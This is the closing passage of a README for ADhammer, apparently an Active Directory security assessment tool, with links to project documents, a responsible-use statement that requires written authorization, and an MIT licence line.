| Release-specific change log | [CHANGELOG.md](https://github.com/icedracon/adhammer/blob/main/CHANGELOG.md) |
| Support and validation state | [docs/VALIDATION.md](https://github.com/icedracon/adhammer/blob/main/docs/VALIDATION.md) |
| Security policy and reporting | [SECURITY.md](https://github.com/icedracon/adhammer/blob/main/SECURITY.md) |
| Contributing guidance | [CONTRIBUTING.md](https://github.com/icedracon/adhammer/blob/main/CONTRIBUTING.md) |

<br />

## Responsible use

Use ADhammer only for authorized, defensive assessment. Get written authorization
from the domain owner before use. The default scan is read-only on a live domain.
Report findings privately to the owner through the agreed reporting channel.

<p align="center">
  <sub>MIT © <a href="https://github.com/icedracon">icedracon</a></sub>
</p>
